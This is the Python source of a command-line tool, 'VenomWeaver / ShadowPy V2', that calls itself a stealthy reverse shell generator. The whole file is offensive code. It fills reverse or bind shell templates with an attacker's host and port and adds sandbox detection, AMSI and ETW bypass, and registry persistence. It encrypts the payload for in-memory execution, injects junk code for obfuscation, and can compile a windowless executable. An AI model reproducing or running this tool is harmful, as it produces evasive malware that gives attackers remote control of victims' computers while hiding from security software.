import argparse
from rich.console import Console
from rich.panel import Panel
from rich.progress import Progress, SpinnerColumn, TextColumn
import os
import sys
import base64
import zlib
import subprocess
import platform

from modules.encryption import xor_encrypt_decrypt, generate_random_key, aes_encrypt, aes_decrypt
from modules.obfuscation import encode_base64, decode_base64, obfuscate_string, deobfuscate_string
from modules.anti_analysis import is_analysis_environment
from modules.polymorphism import inject_junk_code

console = Console()

def display_banner():
    banner = """
██╗    ██╗███████╗███╗   ██╗██╗   ██╗███████╗██████╗  █████╗ ██╗   ██╗███████╗██████╗ 
██║    ██║██╔════╝████╗  ██║██║   ██║██╔════╝██╔══██╗██╔══██╗██║   ██║██╔════╝██╔══██╗
██║ █╗ ██║█████╗  ██╔██╗ ██║██║   ██║█████╗  ██████╔╝███████║██║   ██║█████╗  ██████╔╝
██║███╗██║██╔══╝  ██║╚██╗██║██║   ██║██╔══╝  ██╔══██╗██╔══██║██║   ██║██╔══╝  ██╔══██╗
╚███╔███╔╝███████╗██║ ╚████║╚██████╔╝███████╗██║  ██║██║  ██║╚██████╔╝███████╗██║  ██║
 ╚══╝╚══╝ ╚══════╝╚═╝  ╚═══╝ ╚═════╝ ╚══════╝╚═╝  ╚═╝╚═╝  ╚═╝ ╚═════╝ ╚══════╝╚═╝  ╚═╝
    """
    console.print(Panel(banner, title="[bold red]VenomWeaver / ShadowPy V2[/bold red]", border_style="green"))
    console.print("[bold yellow]Stealthy Reverse Shell Generator[/bold yellow]\n")

def generate_payload(args):
    with Progress(
        SpinnerColumn(),
        TextColumn("[progress.description]{task.description}"),
        transient=True,
        console=console
    ) as progress:
        task1 = progress.add_task("[green]Loading template...", total=100)
        
        # 1. Load the template
        template_path = os.path.join("payload_templates", f"{args.type}.py")
        if not os.path.exists(template_path):
            progress.stop()
            console.log(f"[bold red]Error: Template {template_path} not found.[/bold red]")
            sys.exit(1)
        
        with open(template_path, 'r') as f:
            payload_content = f.read()
        
        progress.update(task1, advance=20)
        
        # 2. Replace placeholders
        if args.lhost:
            payload_content = payload_content.replace("LHOST = \"127.0.0.1\"", f"LHOST = \"{args.lhost}\"")
        payload_content = payload_content.replace("LPORT = 4444", f"LPORT = {args.lport}")
        payload_content = payload_content.replace("LPORT = 4443", f"LPORT = {args.lport}")
        progress.update(task1, advance=20)

        # 3. Add anti-analysis, evasion, persistence and in-memory execution wrapper
        if not args.debug:
            console.log("[yellow]Integrating loader, evasion, and persistence modules...[/yellow]")
            
            anti_analysis_code = f"""import sys\nfrom modules.anti_analysis import is_analysis_environment\nif is_analysis_environment():\n    sys.exit(0)\n"""
            
            evasion_code = ""
            if args.evasion:
                evasion_code = "from modules.evasion import bypass_amsi, bypass_etw\nbypass_amsi()\nbypass_etw()\n"
                
            persistence_code = ""
            if args.persist:
                persistence_code = "from modules.persistence import add_registry_persistence\nadd_registry_persistence()\n"
            
            loader_code = f"""import base64\nimport zlib\nfrom modules.encryption import xor_encrypt_decrypt, aes_decrypt\n
def _in_memory_exec_payload(encoded_payload, decryption_key, decryption_algo):\n    decoded_payload = base64.b64decode(encoded_payload)\n    decrypted_payload = b''\n
    if decryption_algo == "xor":\n        decrypted_payload = xor_encrypt_decrypt(decoded_payload, decryption_key)\n    elif decryption_algo == "aes":\n        decrypted_payload = aes_decrypt(decoded_payload, decryption_key)\n    else:\n        decrypted_payload = decoded_payload

    try:\n        if decrypted_payload[:2] == b'\\x78\\x9c': # Zlib header\n            decrypted_payload = zlib.decompress(decrypted_payload)\n    except zlib.error:\n        pass

    exec(decrypted_payload.decode('utf-8'))

"""
            # This wrapper will be inserted into the payload
            payload_content_to_embed = payload_content.encode('utf-8')

            if args.encryption == "xor":
                key = generate_random_key(args.key_length)
                encrypted_payload = xor_encrypt_decrypt(payload_content_to_embed, key)
            elif args.encryption == "aes":
                key = generate_random_key(args.key_length) # AES key must be 16, 24, or 32 bytes
                if args.key_length not in [16, 24, 32]:
                    console.log("[bold red]Warning: AES key length should be 16, 24, or 32. Using 16.[/bold red]")
                    key = generate_random_key(16)
                encrypted_payload = aes_encrypt(payload_content_to_embed, key)
            else:
                encrypted_payload = payload_content_to_embed
            
            compressed_and_encoded_payload = base64.b64encode(zlib.compress(encrypted_payload)).decode()
            encoded_key = base64.b64encode(key).decode() if key else ""

            final_payload_script = f"""
{anti_analysis_code}
{evasion_code}
{persistence_code}
{loader_code}
_in_memory_exec_payload("{compressed_and_encoded_payload}".encode(), base64.b64decode("{encoded_key}".encode()), "{args.encryption}")
"""
            payload_content = final_payload_script
        
        progress.update(task1, advance=20)

        # 4. Apply Polymorphic Obfuscation (Junk Code)
        if args.obfuscate:
            console.log("[yellow]Applying Polymorphic Obfuscation...[/yellow]")
            payload_content = inject_junk_code(payload_content, intensity=0.3)
            
        progress.update(task1, advance=20)
        
        progress.update(task1, advance=20)
        progress.console.log("[bold green]Payload generated successfully![/bold green]")
        return payload_content

def compile_payload(payload_script_path, output_path):
    with Progress(
        SpinnerColumn(),
        TextColumn("[progress.description]{task.description}"),
        transient=True,
        console=console
    ) as progress:
        task = progress.add_task("[green]Compiling payload to executable...", total=100)
        try:
            # Use --onefile for single executable, --noconsole for no console window (Windows)
            command = ["pyinstaller", "--onefile", payload_script_path, "--distpath", os.path.dirname(output_path), "--name", os.path.basename(output_path).split('.')[0]]
            if platform.system() == "Windows":
                command.append("--noconsole")
            
            subprocess.check_call(command)
            progress.update(task, advance=100)
            console.print(f"[bold blue]Executable compiled to {output_path}[/bold blue]")
        except subprocess.CalledProcessError as e:
            console.print(f"[bold red]Error compiling payload: {e}[/bold red]")
            sys.exit(1)
        except FileNotFoundError:
            console.print("[bold red]Error: PyInstaller not found. Please install it with 'pip install pyinstaller'.[/bold red]")
            sys.exit(1)

def main():
    display_banner()
    parser = argparse.ArgumentParser(description="Generate stealthy reverse shells.")
    parser.add_argument("-t", "--type", choices=["python_reverse_tcp", "python_bind_tcp", "python_tls_reverse_shell"], required=True,
                        help="Type of reverse shell to generate.")
    parser.add_argument("-i", "--lhost", required=False, help="Listening host IP address for reverse shell.")
    parser.add_argument("-p", "--lport", type=int, required=True, help="Listening port for reverse shell.")
    parser.add_argument("-o", "--output", help="Output file path for the generated payload (e.g., shell.py or shell.exe).")
    parser.add_argument("-e", "--encryption", choices=["xor", "aes", "none"], default="xor",
                        help="Encryption algorithm to use (xor, aes, none). Default is xor.")
    parser.add_argument("-k", "--key_length", type=int, default=16, help="Key length for encryption (e.g., 16 for AES-128). Default is 16.")
    parser.add_argument("-c", "--compile", action="store_true", help="Compile the payload to an executable using PyInstaller.")
    parser.add_argument("-d", "--debug", action="store_true", help="Enable debug mode (skip anti-analysis checks).")
    parser.add_argument("--tls", action="store_true", help="Use TLS/SSL for the reverse shell connection (requires python_tls_reverse_shell type).")
    parser.add_argument("--evasion", action="store_true", help="Enable advanced evasion techniques (AMSI & ETW bypass).")
    parser.add_argument("--persist", action="store_true", help="Add registry persistence to the payload.")
    parser.add_argument("--obfuscate", action="store_true", help="Apply polymorphic obfuscation (junk code injection).")

    args = parser.parse_args()

    console.print(f"[bold green]Generating {args.type} payload for {args.lhost if args.lhost else '0.0.0.0'}:{args.lport} with {args.encryption} encryption...[/bold green]")
    
    generated_payload = generate_payload(args)

    if args.compile:
        if not args.output:
            console.print("[bold red]Error: Output path (-o) is required for compilation.[/bold red]")
            sys.exit(1)
        
        # Write the payload to a temporary file for PyInstaller
        temp_payload_path = "temp_payload.py"
        with open(temp_payload_path, "w") as f:
            f.write(generated_payload)
        
        compile_payload(temp_payload_path, args.output)
        os.remove(temp_payload_path) # Clean up temporary file
    else:
        if args.output:
            with open(args.output, "w") as f:
                f.write(generated_payload)
            console.print(f"[bold blue]Payload written to {args.output}[/bold blue]")
        else:
            console.print("[bold blue]\nGenerated Payload (copy and execute):[/bold blue]")
            console.print(generated_payload)

if __name__ == "__main__":
    main()
